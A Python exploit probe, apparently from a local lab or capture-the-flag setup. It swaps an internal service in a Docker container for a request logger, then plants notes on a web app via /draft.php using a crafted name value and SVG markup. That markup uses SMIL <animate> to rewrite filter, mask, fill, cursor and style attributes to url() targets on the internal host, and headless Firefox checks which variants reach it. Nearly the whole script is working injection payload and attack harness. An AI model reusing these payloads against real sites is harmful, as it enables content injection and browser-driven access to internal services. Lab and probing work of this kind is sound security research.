#!/usr/bin/env python3
from __future__ import annotations

import json
import os
import shlex
import struct
import subprocess
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path


ROOT = Path(__file__).resolve().parent
BASE = f"http://127.0.0.1:{os.environ.get('APP_PORT', '28080')}"
CONTAINER = "xdd-codex08-local"
LOG_PATH = "/tmp/codex50_private_hits.log"
PRIVATE = "http://127.0.0.1:9100/archive/receipt"


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


OPENER = urllib.request.build_opener(NoRedirect)


def run(cmd: list[str], **kwargs) -> subprocess.CompletedProcess[str]:
    env = dict(os.environ)
    env.setdefault("DOCKER_HOST", f"unix://{Path.home()}/.colima/default/docker.sock")
    return subprocess.run(cmd, text=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, env=env, **kwargs)


def docker_exec(script: str, timeout: int = 30) -> subprocess.CompletedProcess[str]:
    return run(["docker", "exec", CONTAINER, "bash", "-lc", script], timeout=timeout)


def ensure_stack() -> None:
    ps = run(["docker", "ps", "--filter", f"name=^{CONTAINER}$", "--format", "{{.Names}}"], timeout=10)
    if CONTAINER in ps.stdout.splitlines():
        return
    env = dict(os.environ)
    env["APP_PORT"] = os.environ.get("APP_PORT", "28080")
    env["REVIEW_PORT"] = os.environ.get("REVIEW_PORT", "28081")
    env.setdefault("DOCKER_HOST", f"unix://{Path.home()}/.colima/default/docker.sock")
    p = subprocess.run(["bash", str(ROOT / "02_build_run_local_stack.sh")], cwd=ROOT, text=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, env=env, timeout=180)
    if p.returncode != 0:
        raise RuntimeError(f"stack failed\n{p.stdout[-4000:]}\n{p.stderr[-4000:]}")


def install_private_logger() -> None:
    pre = docker_exec(
        "grep -q codex50_private_logger_body /opt/private_service/service.py && "
        "python3 - <<'PY'\n"
        "import socket\n"
        "s=socket.socket(); s.settimeout(1); s.connect(('127.0.0.1', 9100)); s.close()\n"
        "PY",
        timeout=3,
    )
    if pre.returncode == 0:
        return
    logger_py = r"""from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
LOG = "/tmp/codex50_private_hits.log"
class H(BaseHTTPRequestHandler):
    def log_message(self, fmt, *args): pass
    def do_GET(self):
        with open(LOG, "a") as f:
            f.write(f"{self.command} {self.path} Origin={self.headers.get('Origin','')} Dest={self.headers.get('Sec-Fetch-Dest','')} Mode={self.headers.get('Sec-Fetch-Mode','')}\n")
        body = b"<svg xmlns='http://www.w3.org/2000/svg'><filter id='f'><feFlood flood-color='red'/></filter><mask id='m'><rect width='100%' height='100%' fill='white'/></mask><clipPath id='c'><rect width='10' height='10'/></clipPath><marker id='mk'><circle r='2'/></marker><linearGradient id='g'><stop offset='0' stop-color='red'/></linearGradient></svg>"
        self.send_response(200)
        self.send_header("Access-Control-Allow-Origin", self.headers.get("Origin", "*"))
        self.send_header("Content-Type", "image/svg+xml")
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Cache-Control", "no-store")
        self.end_headers()
        self.wfile.write(body)
ThreadingHTTPServer(("127.0.0.1", 9100), H).serve_forever()
"""
    cmd = (
        "cat > /opt/private_service/service.py <<'EOF_C50'\n"
        + logger_py
        + "\nEOF_C50\n"
        f": > {shlex.quote(LOG_PATH)}\n"
        "python3 - <<'PY'\n"
        "import os, signal\n"
        "for pid in os.listdir('/proc'):\n"
        "    if not pid.isdigit() or int(pid) == os.getpid():\n"
        "        continue\n"
        "    try:\n"
        "        cmd = open(f'/proc/{pid}/cmdline', 'rb').read().replace(b'\\0', b' ')\n"
        "    except OSError:\n"
        "        continue\n"
        "    if b'python3 /opt/private_service/service.py' in cmd:\n"
        "        os.kill(int(pid), signal.SIGTERM)\n"
        "PY\n"
        "for i in $(seq 1 25); do python3 -c \"import socket; s=socket.socket(); s.settimeout(0.1); s.connect(('127.0.0.1',9100))\" >/dev/null 2>&1 || break; sleep 0.1; done\n"
        "nohup python3 /opt/private_service/service.py >/tmp/codex50_private.out 2>/tmp/codex50_private.err &\n"
        "for i in $(seq 1 50); do python3 -c \"import socket; s=socket.socket(); s.settimeout(0.2); s.connect(('127.0.0.1',9100)); s.close()\" && exit 0 || true; sleep 0.2; done\n"
        "cat /tmp/codex50_private.err 2>/dev/null || true\n"
        "exit 1\n"
    )
    p = docker_exec(cmd, timeout=15)
    if p.returncode == 0:
        return
    for _ in range(20):
        check = docker_exec("python3 - <<'PY'\nimport socket\ns=socket.socket(); s.settimeout(1); s.connect(('127.0.0.1', 9100)); s.close()\nPY", timeout=3)
        if check.returncode == 0:
            return
        time.sleep(0.2)
    raise RuntimeError(f"private logger install failed stdout={p.stdout!r} stderr={p.stderr!r}")


def clear_hits() -> None:
    docker_exec(f": > {shlex.quote(LOG_PATH)}", timeout=3)


def read_hits() -> list[str]:
    p = docker_exec(f"cat {shlex.quote(LOG_PATH)} || true", timeout=3)
    return [line for line in p.stdout.splitlines() if line.strip()]


def req(path: str, data: bytes | None = None, headers: dict[str, str] | None = None):
    request = urllib.request.Request(BASE + path, data=data, headers=headers or {})
    try:
        with OPENER.open(request, timeout=10) as res:
            return res.status, dict(res.headers), res.read(1_000_000)
    except urllib.error.HTTPError as exc:
        return exc.code, dict(exc.headers), exc.read(1_000_000)


def raw_name() -> bytes:
    return b"''''" + struct.pack("<H", 0x1800)


def create_raw_note(markup: str, slot: str) -> str:
    body = b"&".join([
        b"name=" + urllib.parse.quote_from_bytes(raw_name()).encode(),
        b"memo=",
        b"slot=codex50-" + urllib.parse.quote(slot).encode(),
    ])
    status, headers, body_bytes = req("/draft.php", body, {"Content-Type": "application/x-www-form-urlencoded"})
    loc = headers.get("Location", "")
    if status != 303 or "id=" not in loc:
        raise RuntimeError(f"draft failed {slot}: {status} {loc!r} {body_bytes[:200]!r}")
    return loc + "&" + urllib.parse.urlencode({"carry": markup})


def run_firefox(path: str, timeout: int = 7) -> str:
    url = "http://127.0.0.1:8080" + path
    cmd = f"""
set -euo pipefail
profile="$(mktemp -d /tmp/codex50-smilpresent.XXXXXX)"
timeout {timeout}s firefox-esr --headless --new-instance --no-remote --profile "$profile" \
  --screenshot /tmp/codex50_smilpresent.png {shlex.quote(url)} \
  >/tmp/codex50_smilpresent.out 2>/tmp/codex50_smilpresent.err || true
sleep 0.8
cat /tmp/codex50_smilpresent.out /tmp/codex50_smilpresent.err || true
rm -rf "$profile"
"""
    p = docker_exec(cmd, timeout=timeout + 8)
    return (p.stdout + p.stderr)[-1000:]


def cases() -> list[tuple[str, str]]:
    base_svg = '<svg width="40" height="40"><defs><filter id="lf"><feFlood flood-color="blue"/></filter><mask id="lm"><rect width="100%" height="100%" fill="white"/></mask><clipPath id="lc"><rect width="10" height="10"/></clipPath><marker id="lmk"><circle r="2"/></marker><linearGradient id="lg"><stop offset="0" stop-color="blue"/></linearGradient></defs>'
    rect = '<rect id="r" width="30" height="30" fill="blue" stroke="blue"/>'
    path = '<path id="p" marker-mid="url(#lmk)" d="M0,0L20,20L40,0"/>'
    end = '</svg>'
    return [
        ("filter-attr", base_svg + '<rect id="r" width="30" height="30" filter="url(#lf)"/><animate href="#r" attributeName="filter" to="url(' + PRIVATE + '?case=filter#f)" begin="0s" dur="0.2s" fill="freeze"/>' + end),
        ("mask-attr", base_svg + '<rect id="r" width="30" height="30" mask="url(#lm)"/><animate href="#r" attributeName="mask" to="url(' + PRIVATE + '?case=mask#m)" begin="0s" dur="0.2s" fill="freeze"/>' + end),
        ("clip-path-attr", base_svg + '<rect id="r" width="30" height="30" clip-path="url(#lc)"/><animate href="#r" attributeName="clip-path" to="url(' + PRIVATE + '?case=clip#c)" begin="0s" dur="0.2s" fill="freeze"/>' + end),
        ("fill-attr", base_svg + rect + '<animate href="#r" attributeName="fill" to="url(' + PRIVATE + '?case=fill#g)" begin="0s" dur="0.2s" fill="freeze"/>' + end),
        ("stroke-attr", base_svg + rect + '<animate href="#r" attributeName="stroke" to="url(' + PRIVATE + '?case=stroke#g)" begin="0s" dur="0.2s" fill="freeze"/>' + end),
        ("marker-mid-attr", base_svg + path + '<animate href="#p" attributeName="marker-mid" to="url(' + PRIVATE + '?case=marker#mk)" begin="0s" dur="0.2s" fill="freeze"/>' + end),
        ("cursor-attr", base_svg + '<rect id="r" width="30" height="30" cursor="default"/><animate href="#r" attributeName="cursor" to="url(' + PRIVATE + '?case=cursor)" begin="0s" dur="0.2s" fill="freeze"/>' + end),
        ("style-attr", base_svg + '<rect id="r" width="30" height="30" style="filter:url(#lf)"/><animate href="#r" attributeName="style" to="filter:url(' + PRIVATE + '?case=style#f)" begin="0s" dur="0.2s" fill="freeze"/>' + end),
    ]


def main() -> int:
    ensure_stack()
    install_private_logger()
    results = []
    for label, markup in cases():
        clear_hits()
        loc = create_raw_note(markup, label)
        ff = run_firefox(loc)
        results.append({"label": label, "location": loc, "hits": read_hits(), "firefox_tail": ff})
    report = {
        "base": BASE,
        "results": results,
        "hit_labels": [r["label"] for r in results if r["hits"]],
    }
    (ROOT / "50_svg_smil_presentation_url_mutation_probe.json").write_text(json.dumps(report, indent=2, sort_keys=True))
    lines = ["# svg smil presentation url mutation probe", f"base={BASE}"]
    for row in results:
        lines.append(f"{row['label']}: hits={row['hits']}")
    lines.append("hit_labels=" + json.dumps(report["hit_labels"]))
    (ROOT / "50_svg_smil_presentation_url_mutation_probe.out").write_text("\n".join(lines) + "\n")
    print("\n".join(lines))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
